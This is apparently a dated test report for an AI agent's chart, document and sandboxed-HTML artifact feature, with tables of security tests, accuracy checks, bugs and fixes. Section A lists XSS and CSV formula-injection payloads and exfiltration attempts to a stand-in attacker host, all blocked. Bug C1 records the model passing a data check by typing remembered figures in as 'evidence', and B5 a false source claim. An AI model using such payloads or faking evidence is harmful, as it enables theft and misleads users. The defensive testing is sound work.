# Artifacts — test cases & results

> Part of [artifacts.md](artifacts.md) · 2026-10-05 · Dev stack, temp users (deleted after the run), real model
> `gemini-3.5-flash-lite`. Automated tests: `backend/tests/test_artifacts.py` (45 tests); full backend suite 544 passed.

## A. Security — attacks actually executed in the browser (Playwright)

Group A stores the payloads **directly in the DB** (bypassing server validation and cleaning) to prove the
frontend contains them on its own. Network monitoring: every request from the page and the frames.

| # | Attack | Result |
|---|---|---|
| A1 | Chart title / label / series / x-axis / warning = `<img src=x onerror=alert(1)>` | ✅ shown as text; 0 `img` in the page; 0 dialogs |
| A2 | Table cell XSS; CSV with `=HYPERLINK(…)`, `+cmd\|…`, `@SUM` | ✅ text; CSV escapes formulas with `'` (−5 stays a number) |
| A3 | Markdown document: `<script>`, `<img onerror>`, `![](https://attacker/?d=secret)`, `javascript:` link | ✅ 0 img / 0 script / 0 `javascript:` links; **no request** to attacker |
| A4 | Mermaid `%%{init: securityLevel loose}%%`, `<img onerror>` + `<script>` in labels, `click … call alert` | ✅ renders inside the sandbox; image blocked by CSP; 0 dialogs |
| A5 | HTML probe: cookie, localStorage, parent DOM, `fetch` API (credentials) + external, WebSocket, external script / CSS / image, form submit, `window.open`, `alert`, `top.location`, `eval`, spoofed `postMessage` | ✅ **all blocked** (SecurityError / CSP / sandbox); origin = `null`; spoofed height ignored (no nonce) |
| A6 | HTML runs `location.href = 'https://example.com'` | ✅ navigation blocked by the page's `frame-src`, frame removed, "tried to navigate away" warning |
| A7 | `<meta http-equiv="refresh">` stored raw | ✅ same as A6 |
| A8 | Label `<tspan onmouseover="alert(8)">` (axis-tick SVG injection in the chart library) | ✅ inert text; 0 elements with `on*`; 0 dialogs after hovering |
| — | **Network**: requests to attacker.example / example.com that **completed** | ✅ **0** (3 attempts, all `FAILED ← csp`) |
| — | Parent page URL unchanged; HTML only runs when *Run preview* is clicked; *Stop* removes the frame | ✅ |
| — | API: another user / list without run_id or session_id | ✅ 404 / empty / 422 (unit tests) |

## B. Data accuracy & full flow (real LLM, chat)

Agent "Data Analyst": `code_execute`, `create_artifact`, `update_artifact`.

| # | Request | Expected | Result |
|---|---|---|---|
| B1 | Quarterly revenue (1.250 / 1.480,5 / 1.320 / 1.910 million), bar chart + total + Q4/Q1 growth | chart verified; numbers from code_execute | ✅ 4/4 verified; 5.960,5 and 52,80% correct |
| B2 | "Switch that chart to a line chart, add a share % table" | `update_artifact` v2 of the same chart; table verified | ✅ v2 (line) + table 10/10 verified; version picker shows v1 ↔ v2 |
| B3 | Order-processing flowchart | Mermaid diagram rendered | ✅ |
| B4 | Interactive compound-interest HTML page | runs in the sandbox, computes correctly | ✅ 100M · 7% · 10 years = 196.715.136 ₫ (correct) |
| B5 | "Chart Vietnam's GDP 2019–2023" — **no source tool** | numbers from memory → **warning** | ✅ 0/5 → red badge + list of values |
| — | Follow-up turns: evidence includes earlier turns' tool results; a model-written history note isn't repeated | ✅ |

## C. Bugs found by testing → fixed

| # | Bug | Fix |
|---|---|---|
| C1 | **Data check bypassed**: the model typed remembered GDP figures into `code_execute` (`print([261.92, …])`) and its output counted as evidence → "verified" | call-level taint: a compute tool's output (code_execute, calculator, json_transform, regex_tool) only counts if every non-constant number in its **input** is already evidence |
| C2 | `update_artifact` given the wrong id (the table just created) → the table was overwritten into a chart | an update keeps the type; a wrong id / type change returns a clear error ("artifact X is the table '…'") |
| C3 | The model copied the history note "[Artifacts shown…]" into its answer | reworded as "[Already shown with this answer: …]", the tool description tells the model not to write it, and the engine strips it from the result |
| C4 | The model sent `columns` / `rows` at the top level → misleading error, 3 retries | both shapes accepted; clearer error messages |
| C5 | **Pre-existing**: `renderMarkdown` used `USE_PROFILES: {html: true}`, which **replaces** `ALLOWED_TAGS` → the allowlist never applied (video / audio / input / button got through) | profile removed, the allowlist now applies; `images: false` for artifact documents |
| C6 | Agent-made HTML could **navigate itself** to another site (an exfiltration channel through the URL) — CSP inside the frame can't stop it | `frame-src 'self'` meta on the app page + load-event guard |
| C7 | The chart library parses axis ticks as SVG (it keeps the attributes of `tspan`) | the server strips `<>`; the frontend strips them again and escapes `&` |
| C8 | Chart: wrong ticks (both reading "Q2"), y unit repeated, y axis not starting at 0 (exaggerated differences), smoothed curve | explicit ticks, unit added once, value axis starts at 0, straight line segments, 5 ticks |
| C9 | Card overflowed the chat bubble; title truncated when the version picker is shown | width `36rem / max-w-full`; title min-width |

## E. User test plan, groups 2–4 — driven through the UI (2026-10-05)

Playwright types and sends each message in the chat, then clicks the buttons a user would; same configuration as
the "Visual Data Analyst" agent (temp user).

| # | Case | Result |
|---|---|---|
| 5 | GDP from memory | ✅ red 0/5; this time the answer itself said "from memory, not looked up" |
| 6 | Look up GDP 2021–2023 then chart it | ❌ → ✅ first failed ("Max steps"): `web_search` (bare ddgs) got "No results" for every query → **fixed** (F1); afterwards a World Bank chart, green 3/3 |
| 7 | Shares adding up to 90% | ✅ the model added "Remaining 10%" itself → the data check flagged exactly **10** as having no source (yellow 1/4) |
| 8 | Returns-process diagram | ✅ renders; View source; SVG (145 KB) and .mmd downloads |
| 9 | Markdown document with a table | ❌ → ✅ unstyled content (F2) → fixed; 0 img, has a table, .md downloads |
| 10 | Compound-interest HTML | ✅ doesn't run before *Run preview*; computes correctly (monthly compounding, 100M·7%·10 years = 200.966.138 ₫); *Stop* removes the frame |
| 11 | HTML that fetches example.com | ✅ the fetch fails, **0 requests left the frame** |
| 12 | HTML redirecting to google.com | ✅ "tried to navigate away" warning, frame removed |
| 13 | Label `<img src=x onerror=alert(1)>` | ✅ shown as text, 0 dialogs |

| # | Bug found | Fix |
|---|---|---|
| F1 | **Pre-existing**: the `web_search` tool called ddgs directly (no API key, no retry) → refused or unrelated results ("weather Hanoi" → "Weather manipulation") → the agent searched until it ran out of steps | uses Deep Research's search (Tavily / Brave when configured, ddgs with throttling + engine fallback) |
| F2 | `.markdown-body` styles were *scoped* in MessageBubble → document artifacts, the run page and streaming text got no formatting | moved to global CSS (`main.css`) |
| F3 | Sending a message from the UI: "vue-query hooks can only be used inside setup()" (WebSocket opened after the send) | app-level query client (commit 8c40cce) |

## D. Known limitations

- The **answer text** is the model's: in B5 the model still claimed "per the World Bank" despite the tool's
  instruction. The artifact warning (badge + list) is deterministic and doesn't depend on the model.
- The data check proves a number **appears** in the evidence (to the precision shown), not that it is the
  **right** number in the right place; small integers (≤ 12) match easily. Taint works per call: data invented
  as a constant inside code that also reads real data isn't distinguished.
- A heavy infinite loop in an HTML artifact can slow the tab (Chrome isolates sandboxed frames into their own
  process; other browsers may not) — the HTML only runs when clicked, and *Stop* removes it.
- Artifacts aren't returned to MCP / A2A clients yet (planned via MCP Apps).
